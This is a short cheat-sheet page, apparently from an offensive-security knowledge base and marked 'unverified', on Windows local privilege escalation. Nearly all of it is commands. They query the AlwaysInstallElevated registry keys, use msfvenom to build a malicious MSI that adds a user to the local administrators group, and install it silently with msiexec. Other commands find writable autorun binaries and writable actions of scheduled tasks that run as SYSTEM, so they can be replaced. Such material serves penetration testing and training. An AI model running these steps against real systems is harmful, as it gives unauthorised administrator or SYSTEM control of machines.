---
title: Registry and scheduled tasks
description: AlwaysInstallElevated, writable autorun binaries, and scheduled tasks that run a writable action as SYSTEM.
status: unverified
origin: privilege-escalation/windows-privesc.md §5, §8
related:
  - windows-privilege-escalation/services
---

## Registry / installer escalation

```text
# AlwaysInstallElevated (both must = 1) → run any MSI as SYSTEM
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/exec CMD="net localgroup administrators USER /add" -f msi -o eq.msi
msiexec /quiet /qn /i eq.msi

# Autorun binaries that are writable
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
accesschk.exe /accepteula -wvu "C:\path\autorun.exe"
```

## Scheduled tasks

```cmd
schtasks /query /fo LIST /v | findstr /i "TaskName Run Author"
# Task runs as SYSTEM but points to a writable binary/script → replace it.
accesschk.exe /accepteula -quvw "C:\path\task_action.exe"
```
